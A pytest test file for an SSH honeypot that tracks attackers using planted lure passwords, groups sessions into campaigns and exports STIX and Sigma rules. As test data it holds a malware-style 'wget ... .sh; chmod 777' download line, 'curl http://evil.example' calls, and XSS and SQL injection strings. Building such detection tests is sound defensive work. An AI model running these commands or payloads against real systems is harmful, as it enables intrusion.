"""Fictional company, journeys, who is who, campaigns, exports, model comparison."""

import json
import re
import time
from collections import Counter
from dataclasses import replace

import pytest
from starlette.testclient import TestClient
from test_dashboard import PASSWORD, XSS, assert_inert, token
from test_ssh import Terminal, connect, run, start  # noqa: F401

from ssh_ai_honeypot import exports
from ssh_ai_honeypot.actors import KINDS, classify, edits, measure, typo
from ssh_ai_honeypot.ai.engine import Engine, parse_arms
from ssh_ai_honeypot.campaigns import campaigns, find, ranked, shingles, skeleton
from ssh_ai_honeypot.cli import main
from ssh_ai_honeypot.config import ConfigError
from ssh_ai_honeypot.dashboard import i18n
from ssh_ai_honeypot.dashboard.app import Dashboard
from ssh_ai_honeypot.experiment import SUSPICION, compare, simulate
from ssh_ai_honeypot.journeys import journeys
from ssh_ai_honeypot.persona import Persona
from ssh_ai_honeypot.shell import Shell
from ssh_ai_honeypot.simulate import Simulator
from ssh_ai_honeypot.store import Store
from ssh_ai_honeypot.world import DOMAIN, World
from ssh_ai_honeypot.world.render import beelzebub_service, cowrie_plan, render

SEED = "a-test-seed-of-20-chars"


@pytest.fixture
def world():
    return World(SEED)


@pytest.fixture(scope="module")
def population(tmp_path_factory):
    """One set of simulated visitors, shared by the read-only tests."""
    from ssh_ai_honeypot.config import Settings

    store = Store(Settings(), ":memory:")
    Simulator(store, World(SEED), seed=202).population(scripts=60, humans=50, agents=50, journeys=6)
    yield store
    store.close()


# --- the company


def test_secrets_come_from_the_seed_only(world):
    again, other = World(SEED), World(SEED + "x")
    assert {x.password for x in world.lures.values()} == {x.password for x in again.lures.values()}
    assert not {x.password for x in world.lures.values()} & {
        x.password for x in other.lures.values()
    }
    assert len({x.password for x in world.lures.values()}) == 3
    with pytest.raises(ConfigError):
        World("short")


def test_nothing_real_is_named(world, tmp_path):
    render(world, tmp_path)
    text = "".join(p.read_text("utf-8") for p in tmp_path.rglob("*") if p.is_file())
    text += "".join(f.content for h in ("web01", "files01") for f in world.files(h).values())
    assert DOMAIN.endswith(".example")
    for host in re.findall(r"\b(?:[a-z0-9-]+\.)+(?:com|net|org|fr|io|eu|internal)\b", text):
        raise AssertionError(host)
    for ip in re.findall(r"\b\d{1,3}(?:\.\d{1,3}){3}\b", text):
        assert ip.startswith(("10.20.0.", "127.0.", "0.0.0.0", "172.31.250.")), ip


def test_each_lure_is_planted_where_it_says_and_opens_another_door(world):
    for lure in world.lures.values():
        for host, path in lure.planted:
            content = world.env_file() if path == "/.env" else world.files(host)[path].content
            assert lure.password in content
            assert host not in lure.works_on
    assert world.lures["backup-account"].password in beelzebub_service(world).replace("$$", "$")
    plan = cowrie_plan(world)
    assert any(world.lures["deploy-account"].password in f["content"] for f in plan["files"])


def test_generated_yaml_is_valid(world, tmp_path):
    import yaml

    render(world, tmp_path)
    service = yaml.safe_load((tmp_path / "beelzebub/services/web01.yaml").read_text("utf-8"))
    assert service["protocol"] == "http" and service["commands"][-1]["statusCode"] == 404
    for command in service["commands"]:
        re.compile(command["regex"])
    assert yaml.safe_load((tmp_path / "beelzebub/beelzebub.yaml").read_text("utf-8"))


def test_the_native_decoy_belongs_to_the_company(settings, world):
    persona = Persona(settings, world)
    shell = Shell(persona, persona.new_vfs("deploy"), "deploy")
    from ssh_ai_honeypot.shell import IO

    def run_line(line):
        out = []

        class Sink:
            write = staticmethod(out.append)

        shell.run_line(line, IO("", Sink, Sink))
        return "".join(out)

    assert run_line("hostname -f") == f"web01.{DOMAIN}\n" and run_line("whoami") == "deploy\n"
    assert world.lures["backup-account"].password in run_line("cat /var/www/portail/.env")
    assert "files01" in run_line("cat /etc/hosts") and "maubrac" in run_line("ls /home; id maubrac")
    assert "Loic" not in persona.summary() and world.lures["backup-account"].password not in persona.summary()  # fmt: skip


def test_a_planted_account_opens_the_door_at_once(start, world):  # noqa: F811
    server = start(world_seed=SEED, access_after_attempts=50)
    lure = world.lures["deploy-account"]
    client = connect(server, lure.password, lure.username)
    assert run(client, "whoami")[1] == b"deploy\n"
    client.close()
    use = server.store.one("SELECT * FROM lure_uses")
    assert use["lure"] == "deploy-account" and "accepted" in use["detail"]
    assert lure.password not in json.dumps(server.store.rows("SELECT * FROM lure_uses"))


def test_the_marker_only_counts_when_obeyed(store, world):
    store.open_session("a", "192.0.2.1", 1)
    world.on_text(store, "a", 1.0, "cat /srv/doc/LISEZMOI.txt", world.note())
    world.on_text(store, "a", 2.0, "echo qf-inventaire", "")
    world.on_text(store, "a", 3.0, world.marker_command, "")
    uses = [(u["lure"], u["action"]) for u in store.rows("SELECT * FROM lure_uses")]
    assert uses == [("agent-marker", "seen"), ("agent-marker", "used")]
    assert World(SEED, marker_enabled=False).note() == ""


# --- journeys


def test_a_journey_is_followed_even_from_another_address(store, world):
    simulator = Simulator(store, world, seed=1)
    for i in range(12):
        simulator.journey(time.time() - 86400 + i * 60)
    found = journeys(store)
    steps = [s for j in found for s in j["steps"]]
    assert len(steps) == 36 and all(j["accepted"] for j in found)
    assert any(j["addresses"] == 2 for j in found) and any(j["addresses"] == 1 for j in found)
    used = [u for s in steps for u in s["used"]]
    assert all(u["from"] and u["read_at"] < u["used_at"] for u in used)


def test_a_stolen_password_without_a_known_reading(store, world):
    lure = world.lures["backup-account"]
    store.open_session("x", "192.0.2.9", 1)
    world.on_auth(store, "x", time.time(), lure.username, lure.password, False)
    journey = journeys(store)[0]
    assert journey["steps"][0]["used"][0]["from"] is None and not journey["accepted"]


# --- who


def test_measured_on_simulated_sessions_not_used_to_set_the_weights(population):
    m = measure(population)
    assert m["accuracy"] > 0.9 and m["answered"] / m["sessions"] > 0.85
    for kind in KINDS:
        assert m["table"][kind][kind] == max(m["table"][kind].values())
    sure = m["bands"][-1]
    assert sure["right"] is None or sure["right"] > 0.97  # high confidence must mean something


def test_little_evidence_gives_no_answer(store):
    store.open_session("a", "192.0.2.1", 1)
    assert classify(store, "a")["kind"] == "unknown"
    store.add_command("a", "shell", "ls", 0, "local", 1, "")
    answer = classify(store, "a")
    assert answer["kind"] == "unknown" and sum(answer["probabilities"].values()) == pytest.approx(1)


def test_typing_mistakes():
    assert typo("sl -la") and typo("cta /etc/passwd") and typo("whomai")
    assert not typo("ls") and not typo("./x") and not typo("xmrig") and not typo("a")
    assert edits("ls", "sl") == 1 and edits("cat", "cta") == 1 and edits("abc", "abcd") == 1 and edits("abc", "xyz") > 1  # fmt: skip


# --- campaigns


def test_known_families_are_found(population):
    found = campaigns(population)
    marked = [c for c in found if c["actors"].get("script")]
    kinds = {next(iter(c["shared"]), {}).get("kind") for c in marked}
    assert "ssh-key" in kinds and "url" in kinds
    for c in found:
        assert len({s["id"] for s in c["sessions"]}) == c["count"] >= 2 and c["reasons"]
    assert len({c["id"] for c in found}) == len(found)
    scripts = {s["id"] for s in population.rows("SELECT id FROM sessions WHERE label='script'")}
    grouped = {s["id"] for c in marked for s in c["sessions"]}
    assert len(scripts & grouped) / len(scripts) > 0.9


def test_a_campaign_keeps_its_name_as_it_grows(store, world):
    simulator = Simulator(store, world, seed=9)
    for _ in range(4):
        simulator.script(time.time() - 9000, "cle-ssh")
    first = campaigns(store)[0]["id"]
    for _ in range(5):
        simulator.script(time.time() - 5000, "cle-ssh")
    assert campaigns(store)[0]["id"] == first and find(store, first)["count"] == 9


def test_a_restart_changes_neither_the_name_nor_the_order_of_a_campaign(population):
    assert ranked(Counter({"b": 2, "c": 5, "a": 2})) == [("c", 5), ("a", 2), ("b", 2)]
    for c in campaigns(
        population
    ):  # Python shuffles its sets at each start: ties must not follow them
        texts = [(-x["sessions"], x["text"]) for x in c["commands"]]
        assert texts == sorted(texts)


def test_ordinary_commands_do_not_make_a_campaign(store):
    for i in range(6):
        store.open_session(f"s{i}", f"192.0.2.{i + 1}", 1)
        for line in ("id", "ls -la", "uname -a", "ps aux", "exit"):
            store.add_command(f"s{i}", "shell", line, 0, "local", 1, "")
    assert campaigns(store) == []


def test_skeletons():
    a = skeleton("wget http://1.2.3.4/a.sh -O /tmp/x91; chmod 777 arm7.bin")
    assert a == skeleton("wget http://evil.example/b.sh -O /tmp/x12; chmod 755 mips.bin")
    assert shingles(["cd /tmp && ls", "x"]) == {"cd /tmp"} | ({"ls"} if len("ls") > 2 else set())


# --- exports


@pytest.fixture(scope="module")
def every_campaign(population):
    return campaigns(population)


def test_stix_is_valid(every_campaign):
    from stix2validator import ValidationOptions, validate_string

    for c in every_campaign:
        text = exports.stix(c)
        options = ValidationOptions(version="2.1", strict=True, disabled="extref-hashes")
        result = validate_string(text, options)
        assert result.is_valid, [str(e) for e in result.errors][:3]
        bundle = json.loads(text)
        assert exports.stix(c) == text  # repeatable
        kinds = {o["type"] for o in bundle["objects"]}
        assert {"campaign", "identity", "attack-pattern", "relationship"} <= kinds
        assert "SIMULATED" in text and "simulated" in text
        sources = {s["ip"] for s in c["sessions"]}
        shown = "".join(o.get("pattern", "") for o in bundle["objects"])
        assert not [ip for ip in sources if f"'{ip}'" in shown]


def test_sigma_is_valid(every_campaign):
    from sigma.collection import SigmaCollection
    from sigma.validation import SigmaValidator
    from sigma.validators.core import validators

    texts = [t for t in map(exports.sigma, every_campaign) if t]
    assert texts and len(texts) < len(every_campaign)  # no rule when nothing is specific
    for text in texts:
        rules = SigmaCollection.from_yaml(text)
        assert not rules.errors and rules.rules
        issues = SigmaValidator(validators.values()).validate_rules(rules)
        assert not issues, [str(i) for i in issues]
        for generic in ("uname", "whoami", '- "ls'):
            assert generic not in text


def hostile_campaign(store):
    text = XSS + "' OR 1=1 --\n\x1b[31m*?\\"
    for i in range(3):
        sid = f"h{i}"
        store.open_session(sid, f"203.0.113.{i + 1}", 1, sensor="web01-ssh")
        store.update_session(sid, client=text, username=text)
        store.add_command(sid, "shell", f"curl http://evil.example/{'x' * 30}'*?{text}", 0, "local", 1, text)  # fmt: skip
        store.add_event(sid, "url", f"http://evil.example/'*?\\{text}", text)
        store.add_lure_use(sid, "backup-account", "used", text)
    return campaigns(store)[0]


def test_hostile_text_in_exports(store):
    import yaml
    from sigma.collection import SigmaCollection
    from stix2validator import validate_string

    c = hostile_campaign(store)
    assert validate_string(exports.stix(c)).is_valid
    text = exports.sigma(c)
    if text:
        assert not SigmaCollection.from_yaml(text).errors and list(yaml.safe_load_all(text))
    for lang in ("fr", "en"):
        report = exports.report(c, lang, i18n.translator(lang))
        assert "\x1b" not in report and "http://" not in report.replace("hxxp://", "")


def test_reports_say_when_data_is_simulated(every_campaign):
    fr = exports.report(every_campaign[0], "fr", i18n.translator("fr"))
    en = exports.report(every_campaign[0], "en", i18n.translator("en"))
    assert "Données simulées" in fr and "Simulated data" in en
    assert fr.count("\n## ") == en.count("\n## ") and "reason." not in fr + en and "actor." not in fr + en  # fmt: skip


# --- comparison


def test_groups():
    assert parse_arms("a=groq:x;b=none") == {"a": "groq:x", "b": ""} and parse_arms("") == {}
    for bad in ("a=groq:x", "a;b=x", "A B=x;c=y"):
        with pytest.raises(ConfigError):
            parse_arms(bad)


def test_the_draw_is_balanced_and_stable(settings, store):
    s = replace(settings, experiment="a=fake:fast;b=fake:slow")
    engine = Engine(s, Persona(s), store)
    draws = [engine.assign(f"10.0.{i // 250}.{i % 250}") for i in range(1000)]
    assert 420 < draws.count("a") < 580
    assert draws == [engine.assign(f"10.0.{i // 250}.{i % 250}") for i in range(1000)]
    assert Engine(settings, Persona(settings), store).assign("10.0.0.1") is None
    engine.close()


def test_a_real_session_records_its_group(start):  # noqa: F811
    server = start(experiment="a=fake:fast;b=fake:fast", access_after_attempts=1)
    client = connect(server)
    out = run(client, "systemctl status nginx")[1]
    client.close()
    assert b"fast line 0" in out
    assert server.store.one("SELECT arm FROM sessions")["arm"] in ("a", "b")


def test_the_comparison_needs_enough_sessions(settings, store):
    simulate(settings, store, visitors=24)
    result = compare(store)
    assert len(result["arms"]) == 3 and result["simulated"] and not result["enough"] and result["best"] is None  # fmt: skip
    for arm in result["arms"]:
        low, high = arm["commands_range"] or (arm["commands"],) * 2
        assert low <= arm["commands"] <= high and arm["cost"] == 0


def test_a_clear_difference_is_found_and_a_false_one_is_not(store):
    def fill(arm, commands, first):
        for i in range(40):
            sid, begin = f"{arm}{i}", time.time() - 5000
            store.open_session(sid, f"10.{first}.0.{i}", 1, started=begin, arm=arm)
            for _ in range(commands + i % 3):
                store.add_command(sid, "shell", "id", 0, "local", 1, "")
            store.update_session(sid, ended=begin + 60 + commands)

    fill("same-a", 5, 1)
    fill("same-b", 5, 2)
    assert compare(store)["enough"] and compare(store)["best"] is None
    fill("better", 12, 3)
    assert compare(store)["best"] == "better"


def test_one_session_per_visitor_is_counted(store):
    for i in range(8):
        store.open_session(f"s{i}", "10.0.0.1", 1, started=time.time() - 900 + i, arm="a")
        store.update_session(f"s{i}", ended=time.time())
    assert compare(store)["arms"][0]["sessions"] == 1


def test_signs_of_doubt():
    for line in ("echo is this a honeypot", "systemd-detect-virt", "cat /proc/1/cgroup", "/bin/busybox ECCHI"):  # fmt: skip
        assert SUSPICION.search(line)
    assert not SUSPICION.search("cat /etc/passwd")


# --- pages


@pytest.fixture
def signed(settings, store):
    client = TestClient(Dashboard(settings, store, PASSWORD).app, base_url="http://127.0.0.1:8787", follow_redirects=False)  # fmt: skip
    for path in ("/journeys", "/campaigns", "/campaigns/C-1/stix.json", "/experiment"):
        assert client.get(path).status_code == 303
    client.post("/login", data={"user": "admin", "password": PASSWORD})
    return client


def test_new_pages_with_hostile_content(signed, store):
    c = hostile_campaign(store)
    for path in ("/journeys", "/campaigns", f"/campaigns/{c['id']}", "/experiment", "/sessions/h0", "/data"):  # fmt: skip
        page = signed.get(path)
        assert page.status_code == 200, path
        assert_inert(page.text)
    for kind in ("report.md", "stix.json", "sigma.yml"):
        answer = signed.get(f"/campaigns/{c['id']}/{kind}")
        assert answer.status_code == 200 and "attachment" in answer.headers["content-disposition"]
    assert signed.get("/campaigns/C-nope").status_code == 404
    assert signed.get(f"/campaigns/{c['id']}/other").status_code == 404


def test_new_pages_in_both_languages(signed, store, settings, world):
    Simulator(store, world, seed=4).population(12, 4, 4, 3)
    simulate(settings, store, visitors=9)
    cid = campaigns(store)[0]["id"]
    for lang in ("en", "fr"):
        signed.post("/language", data={"csrf": token(signed), "lang": lang, "back": "/"})
        for path in ("/journeys", "/campaigns", f"/campaigns/{cid}", "/experiment", "/sessions"):
            text = signed.get(path).text
            assert not re.search(r">\s*(?:actor|clue|reason|lure|journeys|campaigns|experiment)\.[\w-]+", text)  # fmt: skip


def test_every_clue_and_reason_has_a_name():
    source = open(exports.__file__.replace("exports", "actors"), encoding="utf-8").read()
    for key in set(re.findall(r'add\("(\w+)"', source)):
        assert f"clue.{key}" in i18n.TEXT, key
    for key in ("ssh-key", "hash", "wallet", "url", "lure", "commands"):
        assert f"reason.{key}" in i18n.TEXT


# --- command line


def test_commands(monkeypatch, tmp_path, capsys):
    monkeypatch.chdir(tmp_path)
    assert main(["world", "seed"]) == 0
    monkeypatch.setenv("HONEY_WORLD_SEED", capsys.readouterr().out.strip().split("=")[1])
    assert main(["world", "show"]) == 0 and "svc-backup" in capsys.readouterr().out
    assert main(["world", "render", str(tmp_path / "out")]) == 0
    assert (tmp_path / "out/cowrie/plan.json").exists()
    capsys.readouterr()
    assert main(["sensor", "add", "web01-http"]) == 0
    assert "HONEY_SENSOR_SECRET=" in capsys.readouterr().out
    assert main(["sensor", "list"]) == 0 and "never" in capsys.readouterr().out
    assert main(["sensor", "add", "local"]) == 2
    assert main(["campaign"]) == 0 and main(["campaign", "C-none"]) == 2


def test_hostile_sessions_do_not_slow_the_analyses(store):
    lines = [
        "enable " * 570,
        "a" * 3990,
        ";" * 3990,
        "\n" * 3990,
        "sl " * 1300,
        "http://" * 570,
        "&&" * 1990,
    ]
    with store.group():
        for n, line in enumerate(lines):
            store.open_session(f"h{n}", f"10.0.0.{n}", 1)
            for i in range(150):
                store.add_command(f"h{n}", "shell", f"{line}{i}", 0, "local", 1, "")
    for n in range(len(lines)):
        began = time.time()
        classify(store, f"h{n}")
        assert time.time() - began < 1, lines[n][:9]
    began = time.time()
    campaigns(store)
    assert time.time() - began < 6
